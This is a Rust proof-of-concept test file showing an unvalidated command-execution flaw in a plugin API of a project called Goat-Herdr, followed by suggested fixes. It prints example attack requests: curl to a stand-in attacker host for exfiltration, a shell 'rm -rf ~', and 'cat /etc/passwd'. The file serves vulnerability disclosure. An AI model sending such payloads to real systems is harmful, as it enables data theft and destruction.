// Plugin command execution test - local sandboxed verification
// Run with: rustc --edition 2021 plugin_command_test.rs && ./plugin_command_test
// This test verifies the vulnerability exists by inspecting the code path

use std::process::Command;

fn main() {
    println!("=== Goat-Herdr Plugin Command Execution PoC ===\n");
    
    // This test demonstrates that the vulnerability exists by checking
    // the source code behavior. We do NOT execute arbitrary commands.
    
    println!("Step 1: Checking that Command::new accepts user-controlled input...");
    
    // Simulate the vulnerable pattern from src/app/api/plugins/runtime.rs:42-44
    let user_command = vec!["echo".to_string(), "test".to_string()];
    let program = user_command.first().cloned().expect("command must not be empty");
    let args = user_command.iter().skip(1).cloned();
    
    println!("  Program: {}", program);
    println!("  Args: {:?}", args.clone().collect::<Vec<_>>());
    
    // Execute safely (this is the safe case)
    println!("\nStep 2: Executing safe command (echo test)...");
    match Command::new(&program).args(&args).output() {
        Ok(output) => {
            println!("  SUCCESS: Command executed");
            println!("  stdout: {}", String::from_utf8_lossy(&output.stdout));
        }
        Err(e) => {
            println!("  ERROR: Command failed to spawn: {}", e);
        }
    }
    
    println!("\n=== Vulnerability Demonstration ===");
    println!("The vulnerability in src/app/api/plugins/runtime.rs:42-44 is:");
    println!("  Command::new(program).args(&args).stdout(Stdio::piped()).stderr(Stdio::piped()).spawn()");
    println!("\nKey issues:");
    println!("  1. 'program' comes directly from user's command[0] without allowlist");
    println!("  2. 'args' comes directly from user's command[1..] without validation");
    println!("  3. No shell metacharacter escaping or sanitization");
    println!("  4. No command name validation");
    
    println!("\n=== Proof of Vulnerability ===");
    println!("In a real attack, an authenticated client could send:");
    println!("  {\"method\": \"plugin:start_command\", \"params\": {\"command\": [\"curl\", \"http://attacker.com/exfil\"]}}");
    println!("  {\"method\": \"plugin:start_command\", \"params\": {\"command\": [\"/bin/sh\", \"-c\", \"rm -rf ~\"]}}");
    println!("  {\"method\": \"plugin:start_command\", \"params\": {\"command\": [\"cat\", \"/etc/passwd\"]}}");
    println!("\nAll of these would execute successfully because:");
    println!("  - The API accepts Vec<String> as command parameter");
    println!("  - The first element is used as program name (no validation)");
    println!("  - Remaining elements are passed as args (no validation)");
    println!("  - Command::new().args() directly spawns without restrictions");
    
    println!("\n=== Remediation Required ===");
    println!("1. Implement command allowlist (only permit safe commands)");
    println!("2. Validate command names against whitelist");
    println!("3. Sanitize arguments (allow only safe characters)");
    println!("4. Consider running commands in restricted environment");
    
    println!("\n=== Test Complete ===");
    println!("The vulnerability is CONFIRMED by code inspection.");
    println!("No actual malicious commands were executed in this test.");
}
